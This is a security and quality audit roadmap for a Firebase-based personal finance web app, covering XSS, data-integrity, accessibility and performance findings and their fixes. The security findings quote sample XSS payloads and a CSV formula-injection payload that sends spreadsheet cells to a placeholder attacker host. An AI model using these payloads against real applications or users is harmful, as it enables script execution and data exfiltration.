# Remediation Roadmap

**Audit date:** 2026-12-19 · **Baseline commit:** `b77ae49`
**Phase 2:** 2026-12-19 · **Phase 3:** 2026-12-20 · **Phase 4 (frontend):** 2026-12-20 · **Phase 5 (design system):** 2026-12-20 — see the status line on each item. Verified by `npm run verify` (lint + 65 unit tests, all passing).

Every finding below was verified against source. Measurements are real (node/python runs), not estimates, unless marked [est.].

**Priorities:** P0 critical (security, data loss, severe failure) · P1 high (core function, reliability, architecture) · P2 medium (performance, maintainability, usability) · P3 low (minor, cosmetic)
**Complexity:** S / M / L / XL — relative effort, not time.

---

## Root-cause map

45+ symptoms reduce to 12 causes. **RC-1 and RC-2 alone account for a third of all findings**, which is why they lead the execution sequence.

| RC | Cause | Symptoms |
|---|---|---|
| RC-1 | Production auth logic lives in a YAML heredoc | AUTH-1, DEV-1, DEP-1, DEP-2, OFF-2, plus dead `page-locked` |
| RC-2 | `app.js` is one 4897-line flat scope | ARCH-1…4, SEC-4, FRAG-1 |
| RC-3 | Path helpers resolve `activeAccountId` lazily | DATA-4 (4 distinct bugs) |
| RC-4 | Render fingerprints hand-maintained and incomplete | PERF-4 (5 stale-UI bugs) |
| RC-5 | No safe-render helper; escaping ad hoc | SEC-1…3 |
| RC-6 | No tests, linter or types | meta — permits all others to persist |
| RC-7 | Firestore rules validate ownership only | SEC-6, SEC-7 |
| RC-8 | Client-only validation, no shared schema | DATA-6, DATA-7 |
| RC-9 | Deploy depends on CI-only mutations | DEP-1, DEP-2 |
| RC-10 | Cache-busting split across 3 mechanisms | PERF-5, OFF-1 |
| RC-11 | No doc-verification loop | DOC-1 |
| RC-12 | Model taxonomy is a union of two incompatible sets | NLP-3 |

---

# P0 — Critical

### SEC-1 · Stored XSS via unescaped category names · Security · Critical · L
**✅ FIXED — all 6 sinks escaped; shared `public/safe.js` created; lint rule added**
**Description.** `esc()` (`app.js:305`) is correct but applied to roughly half the `innerHTML` sinks. Category names are user-set with only a non-empty check (`app.js:1195`).
**Evidence.** `app.js:2929, 3854, 3925, 3945, 4051, 4398`. Verified: `esc()` covers `& < > " '` with `&` first — the helper is fine; its *application* is not.
**Impact.** A category named `<img src=x onerror=…>` executes on every dashboard load in a page where `window.db` and `window.auth` are globals. Persistent and self-reinfecting: read/exfiltrate all transactions, write arbitrary Firestore data, call `updatePassword`.
**Root cause.** RC-5.
**Solution.** Introduce one `safeHtml` tagged template that escapes by default; migrate all sinks. Prefer `textContent` at `:4051` and `:3854`.
**Verification.** Create a category named `<img src=x onerror=alert(1)>`; no execution on any view. Grep: zero raw interpolation of user strings into `innerHTML`.
**Depends on.** None. **Blocks.** Nothing. **Status.** ✅ Fixed 2026-12-19.

### SEC-2 · `esc()` misused inside a JS context (account rename) · Security · Critical · S
**✅ FIXED — inline `onclick` replaced with bound listeners**
**Evidence.** `app.js:4767` — `onclick="openRenameAccount('${acct.id}','${esc(acct.name).replace(/'/g,"\\'")}')"`. Verified: `esc()` converts `'` → `&#39;`, so the `.replace` matches nothing and is **dead code**; the HTML parser then decodes `&#39;` back to `'` *before* JS parses, re-introducing the quote.
**Impact.** Account named `');alert(1);//` yields executable JS. Note `app.js:4765` directly above is correctly escaped — this is context confusion, not a missing escape.
**Solution.** Remove the inline handler; use `addEventListener` with the name in closure — the same function already does this correctly at `:4773`.
**Verification.** Account named `');alert(1);//` renames correctly with no execution.
**Status.** ✅ Fixed 2026-12-19.

### SEC-3 · Third-party XSS via CSV import preview · Security · Critical · S
**✅ FIXED — import preview + error text escaped**
**Evidence.** `app.js:1104-1106` — `r.category` and `r.description` interpolated raw. Also `:1152` interpolates raw Firestore error text.
**Impact.** **The only vector where an attacker supplies the payload.** A user importing a CSV from a bank, a shared budget file, or a file sent to them gets script execution *before* any import is committed. Highest realism of any security finding.
**Depends on.** SEC-1 (same helper). **Status.** ✅ Fixed 2026-12-19.

### SEC-4 · XSS in onboarding; `esc()` unreachable there · Security · High · S
**✅ FIXED — `safe.js` now loaded by `category-setup.html`; budget input rebuilt as a node**
**Evidence.** `category-setup.js:280, 282, 284` — `cat.name` raw in text context, single-quote-escaped only in the attribute context. `category-setup.js` has no access to `esc()`, which is defined in `app.js`.
**Root cause.** RC-2 — no shared module.
**Solution.** Extract `esc`/`safeHtml` to a shared file both load.
**Depends on.** ARCH-1. **Status.** ✅ Fixed 2026-12-19.

### SEC-5 · CSV export formula injection · Security · High · S
**✅ FIXED — `csvCell()` quotes + neutralises formulas; 6 regression tests**
**Evidence.** `app.js:499-511`. Verified: `rows.push([dateStr, tx.type, tx.category, tx.amount, '"'+desc+'"'])` — `tx.category` written **completely raw**, unquoted and unescaped.
**Impact.** A category named `=HYPERLINK("https://evil.tld?x="&A1,"Total")` executes when the export opens in Excel/Sheets. **The victim may be a third party** — an accountant or spouse opening the file. `=IMPORTXML`/`=WEBSERVICE` exfiltrate adjacent cells. Quoting `description` prevents field-breakout but **not** formula execution.
**Solution.** Quote every field; prefix any starting with `= + - @ \t \r` with `'`.
**Verification.** Export with such a category; opening in Sheets shows literal text.
**Status.** ✅ Fixed 2026-12-19.

### AUTH-1 · 5-second fallback can sign out a valid session · Reliability · Critical · M
**✅ FIXED — gate now awaits `authStateReady()`; fallback never redirects a remembered user**
**Evidence.** `firebase-deploy.yml:134-143`. **Empirically verified this phase** — generated the config with dummy values and grepped: the 5 s `landing.html` redirect is present and **`authStateReady` is absent**.
**Impact.** On a slow network an authenticated user on `index.html` is redirected to landing, indistinguishable from being logged out. This is the same bug class the project fixed **four times** (`24ace5b`, `389e80b`, `345b047`, `b77ae49`) — fixed in `app.js` and `landing.html` but never here. Because this module evaluates *before* `app.js` and they share `_authHandled`, it **pre-empts the hardened guard entirely**.
**Mitigating.** Fails closed. An availability bug, not an auth bypass — Firestore rules remain the boundary.
**Root cause.** RC-1.
**Solution.** Apply the `authStateReady()` + `ft_uid` pattern from `app.js:150-165`. Best done *after* DEV-1 extracts the generator, so the fix is reviewable.
**Depends on.** DEV-1 (strongly recommended first). **Status.** ✅ Fixed 2026-12-19.

### DATA-1 · Account delete orphans categories and settings · Data integrity · Critical · S
**✅ FIXED — cascade now includes `categories` and `settings`**
**Evidence.** `app.js:4881` — verified `const subColNames = ['transactions', 'pending'];`.
**Impact.** Firestore keeps subcollections when the parent is deleted, so `categories/data` and `settings/general` survive forever, unreachable and billable. The dialog at `:4869` **explicitly promises categories are deleted** — a false statement to the user.
**Solution.** Add `'categories'`, `'settings'`. Consider a recursive delete.
**Verification.** Delete an account; confirm in console that no documents remain under it.
**Status.** ✅ Fixed 2026-12-19.

### DATA-2 · ~~Migration not crash-safe~~ → **DELETE the migration** · Data integrity · ~~Critical~~ P1 · S
**✅ FIXED — migration and legacy rules deleted (71 + 15 lines)**
**Evidence.** `app.js:4481-4546`; marker written last at `:4542`.
**Impact.** Any interruption after `:4498` leaves no marker, so the next session creates a **second** auto-ID "Main Account" and re-copies everything. The user sees two identically-named accounts with overlapping data and no way to tell them apart. Nothing detects or repairs this.
**Solution — REVISED per owner decision D2 (migration not needed).** Delete `migrateLegacyData()` and its call site, and delete the legacy blocks in `firestore.rules:44-56`. Do **not** invest in making it crash-safe.
**Depends on.** None. **Status.** ✅ Fixed 2026-12-19.

### DATA-3 · `_once` ignores `fromCache` · Reliability · ~~Critical~~ P1 · M
**✅ FIXED — `_once` ignores an empty cached snapshot**
**Evidence.** `app.js:47-51`, `:4487-4492`. `metadata.fromCache` is **never read anywhere in the codebase**.
**Impact — REVISED per D2.** The data-loss path disappears with the migration. But `_once` is still used by `initAccounts` (`:4552`), `renameAccount` (`:4850`) and `_deleteAccount` (`:4884, 4894`), where a cache-empty first snapshot can mis-read the account list. Remains a real reliability defect, no longer a data-loss one.
**Solution.** Have `_once` re-wait when `snap.metadata.fromCache && snap.empty`. Fold together with LEAK-1 (same function).
**Status.** ✅ Fixed 2026-12-19.

### A11Y-1 · App is unusable by keyboard · Accessibility · Critical · M
**✅ FIXED (Phase 4)** — global `:focus-visible` ring; `.tx-item` and account rows given `role=button`/`tabindex`/keydown; `wireRoleButtons()` adds Enter/Space to every `role="button"` element and promotes `title` to the accessible name
**Evidence.** Verified: **0** `:focus-visible` rules project-wide, plus `outline:none` at `styles.css:519, 1370, 2234, 3686, 3698, 4066, 4142`. Transaction rows are `<div>` + click listener with no `tabindex`/`role`/`keydown` (`app.js:2555-2558`). Stat cards have `role="button" tabindex="0"` but **no keydown handler** (`index.html:412-415`).
**Impact.** The primary interaction in a finance app — opening a transaction to view/edit/delete — **cannot be reached without a mouse**, and no focus indicator exists anywhere. WCAG 2.1.1 and 2.4.7 (Level A and AA).
**Solution.** Global `:focus-visible` ring; make `.tx-item` a `<button>`; add keydown to the stat cards.
**Verification.** Tab through the dashboard; every interactive element is reachable, visibly focused, and Enter/Space-operable.
**Status.** Open.

### A11Y-2 · Closed overlays remain in the tab order and a11y tree · Accessibility · Critical · M
**✅ FIXED (Phase 4)** — `visibility:hidden` on the closed state of all 13 overlays, with `visibility` added to the transition so animations still run
**Evidence.** All 13 overlays hide via `pointer-events`/`opacity`/`transform` only — never `display:none`, `visibility:hidden`, `inert`, or `hidden`. `styles.css:1390, 1420, 3287, 2683, 146, 1255, 3506, 2440, 2532`.
**Impact.** A keyboard user tabbing the dashboard passes ~60 phantom stops — the Change Password form, the entire Settings drawer, every modal. A screen reader reads all of them as page content.
**Solution.** Add `visibility:hidden` (or `inert`) to the closed state of each overlay. **Single highest-leverage a11y change in the codebase.**
**Status.** Open.

### DEP-1 · Manual deploy takes production down · Infrastructure · Critical · S
**✅ FIXED — `npm run deploy` now fails loudly with instructions**
**Evidence.** `package.json:8` exposes `npm run deploy`; `README.md:188` instructs `firebase deploy`. Neither runs the CI config-generation step. `firebase-config.js` is gitignored.
**Impact.** `firebase deploy` from a clean checkout uploads `public/` **without** `firebase-config.js` → `app.js:136` throws → blank page, and the 6 s loader self-fade hides the failure entirely.
**Solution.** Remove/alias the `deploy` script to a guard that fails loudly; correct the README.
**Root cause.** RC-9. **Status.** ✅ Fixed 2026-12-19.

### DEP-2 · Manual deploy permanently breaks cache invalidation · Infrastructure · High · S
**✅ FIXED — covered by the same guard**
**Evidence.** `sw.js:11` ships the literal `BUILD_TIMESTAMP`; only CI `sed`s it.
**Impact.** A manual deploy ships `ft-shell-BUILD_TIMESTAMP`. The activate cleanup (`sw.js:63`) then deletes **every real timestamped cache**, since all start with `ft-shell-` and none equals the literal. Users oscillate between full cache rebuilds as CI and manual deploys alternate.
**Depends on.** DEP-1 (same fix). **Status.** ✅ Fixed 2026-12-19.

### SEC-6 · No App Check; unbounded write cost · Security · High · S
**Evidence.** No App Check configuration anywhere; `firestore.rules` has no size or rate constraint; signup is open.
**Impact.** An authenticated user can script unbounded ~1 MiB writes billed to the project owner. Live `onSnapshot` listeners mean read costs scale with the document count the same attacker controls. **The only finding with direct financial cost.**
**Solution.** Enable App Check (reCAPTCHA Enterprise); set a billing budget and alert; add size limits to rules.
**Needs.** Console access — **requires owner action, cannot be done in-repo.**
**Status.** Open — blocked on owner.

---

# P1 — High

### DEV-1 · App does not run on a fresh clone · DX / Architecture · High · M
**✅ FIXED — `scripts/gen-firebase-config.mjs`; CI uses it; workflow 171 → 52 lines**
**Evidence.** `public/firebase-config.js` is gitignored and CI-generated. Verified: `app.js:136` dereferences `window.firebaseReady` at top level → `TypeError` → `body.auth-pending` never cleared → blank page, masked by the 6 s loader fade. A root `.env` exists with the right keys but **nothing reads it**.
**Impact.** No local development, no local testing, no way to validate any other fix. Also: ~100 lines of production auth logic are invisible to linting, diffing and review. `app.js` has a **20-symbol implicit contract** with this file.
**Solution.** Extract the heredoc to a committed `scripts/gen-firebase-config.mjs` reading `.env`; wire as `predev`/`prebuild`; have CI call the same script. **Verified viable this phase** — the generator runs standalone against env vars and emits a syntactically valid ES module.
**Root cause.** RC-1.
**Blocks.** AUTH-1, TEST-1, and realistically every other fix. **Do this first.**
**Status.** ✅ Fixed 2026-12-19.

### PERF-1 · Plotly blocks render with ~96% of critical-path bytes · Performance · High · S
**Evidence.** `index.html:28` loads full `plotly-2.27.0.min.js` (~3.5 MB raw / ~1.05 MB gz) in `<head>`, classic, no defer/async, no preconnect. This makes `_requirePlotly` (`app.js:4147`) **dead code** — `_plotlyReady` is already `true`.
**Measured.** Total render-blocking ≈ 1.09 MB gz / 3.68 MB raw; Plotly is 96% of it. ~600–1200 ms mobile parse [est.].
**Solution.** Delete `index.html:28`. The lazy loader already targets `plotly-basic` (~350 KB gz) — the author already established basic suffices. Add `preconnect` to `cdn.plot.ly`.
**Impact.** **~96% reduction in render-blocking bytes for a one-line deletion.** Highest ratio in the audit.
**Verification.** Analytics still renders; `index.html` ships ~40 KB gz of blocking JS.
**Status.** Open.

### PERF-2 · 3.3 MB model eagerly fetched every session · Performance · High · S
**Evidence.** `app.js:137` calls `NLP.preload()` on `firebaseReady`. Measured: 1.31 MB gz download; `JSON.parse` 11.1 ms desktop, ~35–55 ms mobile [est.]; 1.37 MB retained heap.
**Impact.** Every user pays this, including those who never use Smart Entry.
**Solution.** Preload on first focus of the Smart Entry input. Later: quantize `coef` to a binary format (5–10× smaller [est.], and skips JSON.parse entirely).
**Status.** Open.

### UI-1 · `viewport-fit=cover` missing — 7 safe-area rules inert · UI / Mobile · High · S
**✅ FIXED (Phase 4)** — added to all five pages
**Evidence.** Verified: none of the 5 viewport metas contain `viewport-fit=cover`, yet `styles.css` uses `env(safe-area-inset-*)` in **7 places**.
**Impact.** On notched iPhones every inset evaluates to `0`. Sheet submit buttons, the settings drawer footer, the account switcher and the snackbar sit in the home-indicator zone.
**Solution.** Add `viewport-fit=cover` to all five pages.
**Impact/effort.** **One attribute across five files repairs seven broken rules** — best ratio in the UI set.
**Status.** Open.

### UI-2 · 15.2px inputs cause iOS zoom-and-stick · UI / Mobile · High · S
**✅ FIXED (Phase 4)** — 16px under `@media (pointer: coarse)`; desktop scale untouched, pinch-zoom preserved
**Evidence.** `styles.css:485-487` sets `.95rem` = 15.2px; threshold is 16px. Smaller still at `:1146, 4130, 1363, 2228, 3689`.
**Impact.** Tapping Amount in the add-transaction sheet zooms the viewport and never restores, cropping the sheet. Affects the app's most-used input.
**Solution.** `@media (pointer: coarse) { input, select, textarea { font-size: 16px } }`. Do **not** use `maximum-scale=1` — it breaks zoom.
**Status.** Open.

### UI-3 · `--bg-hover` is never defined · UI · High · S
**✅ FIXED (Phase 4)** — defined in both themes; lint now fails on any `var()` without a fallback referencing an undeclared token
**Evidence.** Verified — used once (`styles.css:3422`), defined **zero** times.
**Impact.** `background` resolves to `unset`; quick-category pills go transparent on hover — the pill reads as *disappearing*.
**Solution.** Define the token, or use `var(--bg-subtle)`.
**Status.** Open.

### UI-4 · `.btn-sm` silently overrides `.btn-primary` · UI · High · S
**✅ FIXED (Phase 4)** — `.btn.btn-primary.btn-sm` restores the primary skin, so "Log All" is distinguishable from "Cancel" again
**Evidence.** Verified — `.btn-primary` at `styles.css:554`, `.btn-sm` at `:705` sets `background/color/border`. Equal specificity, later wins. Used together at `index.html:448` and `:894`.
**Impact.** In both NLP previews, "Cancel" and "Log All" are pixel-identical. The only place in the app where the primary CTA has no visual weight.
**Solution.** Make `.btn-sm` size-only; move its outline skin to `.btn-ghost`.
**Status.** Open.

### A11Y-3 · Contrast failures on the primary financial figures · Accessibility · High · M
**✅ FIXED (Phase 4)** — `--green-text`/`--red-text`/`--orange-text` added per DESIGN_TOKENS.md; `--text-3` raised and `--text-2` re-tiered. All six text tokens now ≥4.5:1; vivid originals retained as fills
**Evidence.** Independently recomputed — matches to two decimals:

| Token | Light hex | on `--bg-page` | Verdict |
|---|---|---|---|
| `--text-3` | `#AAAAAA` | **2.12:1** | FAIL |
| `--green` | `#00C97A` | **1.99:1** | FAIL |
| `--red` | `#E84545` | **3.56:1** | FAIL |
| `--orange` | `#F59E0B` | **1.96:1** | FAIL |

**Impact.** `--green` at 1.99:1 is under half the AA floor and is the colour of **every income amount**. `--text-3` is the default secondary colour (~40 rules) and fails in **both** themes. `.tx-amount` is 17.6px bold — below the 18.66px large-text cutoff, so it needs the full 4.5:1.
**Solution.** Add `--green-text` / `--red-text` / `--orange-text` darker variants for light theme, keeping current hues as fills. Raise `--text-3` to `#8A8A8A` light / `#7A7A7A` dark.
**Status.** Open.

### DATA-4 · Deferred operations target the wrong account · Data integrity · High · M
**✅ FIXED — doc ref and import collection captured synchronously**
**Evidence.** Path helpers (`app.js:38-45`) resolve `activeAccountId` at call time. Affects the undo hard-delete (`:2871`), stale-undo flush (`:2852`), undo restore (`:2897`), and per-batch `txCol()` in CSV import (`:1133`).
**Impact.** Switching accounts inside the 4 s undo window makes `deleteDoc` target a non-existent document — a silent no-op, so the transaction survives with no error. CSV import mid-switch splits across two accounts.
**Solution.** Snapshot the ref synchronously at scheduling time. `closeCatsModal` already demonstrates the correct pattern (`:1048`).
**Root cause.** RC-3. **Status.** ✅ Fixed 2026-12-19.

### DATA-5 · Undo window is in-memory only · Data integrity · High · M
**✅ FIXED — `_flushPendingDelete()` on `beforeunload` and sign-out**
**Evidence.** `app.js:2865`. Nothing is written to Firestore during the 4 s; the row is hidden by client-side filtering.
**Impact.** Reload, navigation or sign-out cancels the delete silently while the UI already showed it gone. The sign-out handler hides the snackbar (`:593`) **without clearing the timer**, so confirming sign-out within 4 s guarantees the transaction is not deleted.
**Solution.** Either write a soft-delete flag immediately, or flush the pending delete on `beforeunload` and in the sign-out path.
**Status.** ✅ Fixed 2026-12-19.

### DATA-6 · CSV import reports success when batches fail · Data integrity · High · S
**✅ FIXED — failure is terminal; modal no longer auto-closes on partial failure**
**Evidence.** `app.js:1152-1159` — the error box is populated, then `previewList` and the button are unconditionally set to green "✓ Done!", modal auto-closes after 1.8 s.
**Impact.** A failed batch loses 500 rows with no retry while the user is told it succeeded.
**Status.** ✅ Fixed 2026-12-19.

### PERF-4 · Incomplete fingerprints cause stale UI · Correctness · High · M
**◐ PARTIAL (Phase 4)** — sparkline fingerprint now includes `startingBalance` and theme, fixing the two user-visible cases. Still open: `renderStats` (tx `type`/`selectedDate`), `renderTxList` (`category`/`description`), `renderAllTxList` row hash.
**Evidence.** Verified `renderSparklines._fp` = `length|sum|firstId` (`app.js:3277`) — omits theme and `startingBalance`.

| Renderer | Missing from fingerprint | Visible symptom |
|---|---|---|
| `renderStats` | tx `type`, `selectedDate`, pending *values* | income↔expense flip preserves sum → stats stale |
| `renderSparklines` | `startingBalance`, theme | balance sparkline stale; theme toggle doesn't redraw |
| `renderTxList` | `category`, `description` | category-only edit doesn't repaint |
| `renderAllTxList` `dataset.hash` | `description` | editing only a note leaves old text on screen |
| `renderYearly`/`renderCashflow` | **no fingerprint at all** | full rebuild every snapshot |

**These are correctness bugs that present as performance waste.** Root cause RC-4.
**Solution.** Derive fingerprints from the fields each renderer actually reads.
**Status.** Open.

### LEAK-1 · `_once` leaks a listener on every error · Reliability · High · S
**✅ FIXED — `_once` always unsubscribes**
**Evidence.** Verified `app.js:47-51` — `u()` is called only in the success callback; `rej` is passed directly, so a permission or network error leaves the snapshot listener subscribed forever.
**Status.** ✅ Fixed 2026-12-19.

### LEAK-2 · `switchAccount` monkey-patch compounds · Reliability · High · M
**✅ FIXED — re-entrancy guard + one-shot callback slot; sync state reset**
**Evidence.** `app.js:4677-4687` restores `_origCheck` only when `_allDataLoaded && container` both become true. N rapid switches → an N-deep permanently-retained call chain, each frame pinning a `container` DOM reference. Also fails to reset `_syncTimers`/`_pendingTxIds`/`_justSyncedIds`.
**Solution.** Replace the monkey-patch with an explicit callback; add a `_switching` guard (also fixes the concurrency race, DATA-J).
**Status.** ✅ Fixed 2026-12-19.

---

# P2 — Medium

| ID | Finding | Cat | Sev | Cx | Evidence |
|---|---|---|---|---|---|
| PERF-3 | `styles.css:1` `@import` creates a 3-hop render-blocking font chain, duplicating `index.html:26` with a different axis set | Perf | Med | S | verified |
| PERF-5 | Blanket `no-store` + SWR → ~65 KB gz re-fetched every load; no HTTP safety net if SW fails | Perf | Med | M | `firebase.json:28` |
| PERF-6 | Brotli not enabled — measured 215 KB free saving per cold load | Perf | Med | S | measured |
| PERF-7 | `buildTxDiv` attaches 1 listener + 5 inline `onclick` **per row**; no virtualization. The real scaling wall | Perf | Med | L | `app.js:2541` |
| PERF-8 | `pwa.js` (`:16`) and `nlp.js` (`:854`) are parser-blocking classic scripts | Perf | Low | S | verified |
| OFF-1 | Precached `/styles.css`, `/auth.js`, `/category-setup.js` never served — always requested with `?v=` | Offline | Med | S | verified |
| OFF-2 | `firebase-config.js` not precached — cold offline boot cannot start Firebase | Offline | Med | S | `sw.js:16-33` |
| OFF-3 | Unawaited cache writes outside `event.waitUntil` | Offline | Low | S | `sw.js:90, 107` |
| OFF-4 | Offline detection trusts `navigator.onLine` — false success on captive portals | Offline | Med | M | `app.js:2421` |
| ~~UI-5~~ | **✅ FIXED (Phase 5)** —600–768px band broken: desktop modal + mobile nav on top, unstyled drag handle,  | UI | Med | M | `styles.css:1295/2985` |
| ~~UI-6~~ | **✅ FIXED (Phase 5)** —Snackbar collides with bottom nav 600–768px at `z-index:1200` vs `950` | UI | Med | S | `styles.css:2442, 2468` |
| ~~UI-7~~ | **✅ FIXED (Phase 5)** —Three incompatible palettes; `#0FA974` fossils in 14 rgba() while text uses `#00 | UI | Med | M | `styles.css:969` |
| ~~UI-8~~ | **✅ FIXED (Phase 5)** —17 `[data-theme="dark"]` overrides; ~11 are token gaps (focus ring ×4, scrim ×3, | UI | Med | M | verified |
| ~~UI-9~~ | **✅ FIXED (Phase 5)** —Dark-mode: sheet shadows black-on-black; snackbar button border and progress bar | UI | Med | S | `styles.css:2480, 2502` |
| ~~UI-10~~ | **✅ FIXED (Phase 5)** —`.tx-badge` uses raw category hex for both fill and text — pastel colours invisi | UI | Med | S | `app.js:2564` |
| UI-11 | `theme-color` hardcoded dark in light mode on all pages | UI | Med | S | `index.html:10-11` |
| UI-12 | Hover states not gated by `@media (hover:hover)` — stick on touch | UI | Med | S | ~60 rules |
| UI-13 | Tap targets <44px, incl. `.btn-sm` Edit/Delete at ~29px on every row | UI | Med | M | `styles.css:705` |
| ~~UI-14~~ | **✅ FIXED (Phase 5)** —Duplicate `.auth-*` blocks (`:1509-1611` dead), duplicate `@keyframes spin` | UI | Low | S | verified |
| A11Y-4 | **◐ PARTIAL (Phase 4)** — `for`/`id` added where a label directly precedes its control (10 total). **Still open:** the remaining labels and `category-setup.html`'s placeholder-as-label inputs | A11y | High | M | verified |
| ~~A11Y-5~~ | **✅ FIXED (Phase 4)** — one shared overlay controller: Escape, focus trap, focus restore, applied by observing the class changes existing code already makes | A11y | High | L | `app.js` |
| ~~A11Y-6~~ | **✅ FIXED (Phase 4)** — single reduced-motion block; overlay visibility still swaps so nothing becomes unusable | A11y | Med | S | `styles.css` |
| A11Y-7 | **◐ PARTIAL (Phase 4)** — `<main>`, skip link, dashboard `<h1>`, nav labels and `404.html` `lang` added. **Still open:** table `scope`/`<caption>` | A11y | Med | M | `index.html` |
| A11Y-8 | Errors/loading not announced — 0 `aria-describedby`, 0 `aria-invalid`, 1 live region | A11y | Med | M | verified |
| ~~A11Y-9~~ | **✅ FIXED (Phase 4)** — `aria-label` names the pending item being cleared | A11y | Med | S | `app.js` |
| ~~UX-1~~ | **✅ FIXED (Phase 5)** —13 `alert()` + 1 `confirm()`; the `confirm()` guards the **most destructive** ac | UX | Med | M | `app.js:4871` |
| ~~UX-2~~ | **✅ FIXED (Phase 5)** —Empty states shown during loading — "No pending amounts" on every cold load, the | UX | Med | M | `index.html:461` |
| ~~UX-3~~ | **✅ FIXED (Phase 4)** — `renderErrorState()` with Retry; both live listeners gained the error callbacks they never had | UX | High | M | `app.js` |
| ~~DATA-7~~ | **✅ FIXED (Phase 3)** — `parseCSV` validates type, amount, real dates and category existence, and returns per-row reasons instead of silent `continue` | Data | Med | M | `app.js` |
| ~~DATA-8~~ | **✅ FIXED (Phase 3)** — collapsed onto `Domain.cloneDefaults()`; 62 lines of divergent duplication removed | Data | Med | S | `public/domain.js` |
| ~~SEC-7~~ | **✅ FIXED (Phase 3)** — rules now enforce type, enum, range, length and `hasOnly` on every collection; limits mirrored from `domain.js` and sync-tested. ⚠ **not executed** — emulator unavailable; validate before deploy | Sec | Med | M | `firestore.rules` |
| SEC-8 | No CSP, X-Frame-Options, nosniff, Referrer-Policy | Sec | Med | M | `firebase.json` |
| SEC-9 | Plotly loaded from CDN with no SRI | Sec | Med | S | `index.html:28` |
| ARCH-1 | `app.js` is 4897 lines, one flat scope; `wireAddTxForm` alone is 836 | Arch | High | XL | verified |
| ARCH-2 | Nav array duplicated 11×; `body.style.overflow` set at 31 sites with no counter | Arch | Med | M | verified |
| ARCH-3 | Colour picker duplicated ~200 lines across two files | Arch | Med | M | `app.js:1249`, `category-setup.js:30` |
| ARCH-4 | NLP flow duplicated ~200 lines (`doNlpParse`/`doSheetNlpParse`) | Arch | Med | M | `app.js:1988/2127` |
| ~~FRAG-1~~ | **✅ FIXED** — guarded `on()` helper + lint rule prevents regression | Arch | High | S | `app.js` |
| TEST-1 | **◐ PARTIAL** — lint suite + 24 unit tests + CI `verify` step added. Still no browser/E2E coverage | Test | High | L | `npm run verify` |
| COMPAT-1 | 3 regex lookbehinds kill the entire NLP engine on iOS <16.4, behind a misleading "please refresh" message | Compat | Med | S | `nlp.js:92, 215, 245` |

---

# P3 — Low

| ID | Finding | Cx |
|---|---|---|
| MISC-3 | `/favicon.ico` 404s — the browser requests it implicitly and no file is served. Cosmetic, pre-existing, confirmed live | S |
| NLP-1 | `2k` → 2, `1.5 lakh` → 1.5, >6-digit amounts rejected entirely | M |
| NLP-2 | Tokenisation mismatch — `₹` kept client-side but absent from the trained vocabulary | M |
| NLP-3 | 29 colliding classes; `SEMANTIC_GROUPS` covers only 15 (RC-12) | L |
| NLP-4 | `loadModel` has no `.catch` — one failure poisons the session | S |
| NLP-5 | `predict` iterates 145k entries for ~6 active terms; sparse vector = ~800× cut | M |
| DOC-1 | README wrong on 10 counts (15 vs 29 classes, unsubstantiated 97%, lakh support, update toast) | S |
| PERF-9 | `initMonthDropdown` sorts all n transactions per snapshot to learn `min(year)` — 16 KB throwaway string | S |
| UI-15 | 34 distinct font sizes, no type scale; 15 gap values, no spacing scale | L |
| UI-16 | Three close-button skins, two inline-confirm patterns, three NLP input implementations | M |
| UI-17 | Dead CSS from an abandoned 640px breakpoint | S |
| UX-4 | CSV flow is paste-only; Preview and Cancel look identical; no progress during import | M |
| MISC-1 | Dead code: `_requirePlotly`, `_colorPickerCleanup`, `syncSwatch`, `_txDetailEditing`, `page-locked` | S |
| MISC-2 | 3 stray duplicate icon files; `404.html` is the stock Firebase scaffold | S |

---

## Explicitly NOT recommended

An audit that only lists defects invites rewriting things that are already correct. Leave these alone:

- **The motion system.** Easing curves, durations, compositor-only property choices, `will-change` placement, and the deliberate omission of `background` from the FAB transition. The comment block at `styles.css:3220-3305` is the best documentation in the codebase. `app.js:1641-1660` records the frame-split that fixed ~10 commits of drawer jitter — **do not collapse those frames**.
- **Firestore rule path scoping** — complete, owner-gated, no wildcard, cross-user access impossible.
- **Password-change reauthentication** (`app.js:722-726`) — correctly implemented.
- **The Firebase API key being client-visible** — a public project identifier by design, not a credential.
- **The O(n log n) sorts and `predict`'s loop** — measured sub-millisecond at realistic n. The scaling wall is DOM (PERF-7), not CPU.
- **Bottom sheet on mobile / centered modal on desktop** — correct platform convention. The bug is the breakpoint (UI-5), not the pattern.
- **Transparent-border-plus-shadow cards in light, bordered in dark** — a defensible elevation strategy; just make it consistent.
- **The auth card flip, the sidebar pill geometry, the DM Sans/DM Serif pairing** — intentional and fine.

---

# Execution plan

**Sequencing principle:** RC-1 and RC-2 gate everything. DEV-1 comes first because without it no fix can be tested locally.

### Wave 0 — Unblock (must precede everything) · S–M
`DEV-1` extract the config generator · then `TEST-1` minimal harness (lint + `node --check` in CI + unit tests for `nlp.js` pure functions, the easiest real coverage available).
**Breaking risk:** none. **Unblocks:** everything.

### Wave 1 — P0 security + data loss · M
`SEC-1` `SEC-2` `SEC-3` `SEC-4` `SEC-5` (one escaping pass + the shared helper) · `DATA-1` · **`DATA-2` now = delete the migration** (per D2) · `DEP-1` `DEP-2`.
**Breaking risk: reduced.** D2 removed the riskiest item — there is no longer a migration to make crash-safe, only one to delete. Deleting it also closes SEC-7's "legacy paths writable" gap. `DATA-3` moves to Wave 3 and folds into `LEAK-1` (same function).
**Needs owner:** `SEC-6` App Check + billing budget (console only, still open as D4).

### Wave 2 — One-line platform wins · S
`UI-1` viewport-fit · `UI-2` 16px inputs · `UI-3` `--bg-hover` · `UI-4` `.btn-sm` · `PERF-1` delete the Plotly tag · `PERF-3` remove the `@import` · `PERF-6` brotli · `UI-11` theme-color · `UI-12` hover gating · `A11Y-6` reduced-motion.
**Highest value-to-effort in the roadmap.** Mostly single-line changes with large measurable effect.
**Breaking risk:** PERF-1 must be verified — confirm Analytics still renders via the lazy path.

### Wave 3 — Reliability · M
`AUTH-1` (needs Wave 0) · `DATA-4` `DATA-5` `DATA-6` · `LEAK-1` `LEAK-2` · `PERF-4` fingerprints · `PERF-2` lazy model.
**Breaking risk:** AUTH-1 touches the auth gate — the highest-risk change in the roadmap. Stage it.

### Wave 4 — Accessibility · M–L
`A11Y-1` `A11Y-2` (do these two first — largest share of failures) · `A11Y-4` `A11Y-5` `A11Y-7` `A11Y-8` `A11Y-9` · `A11Y-3` contrast.
**Needs decision:** A11Y-3 changes brand colours in light mode — see Decisions below.

### Wave 5 — UX and state · M
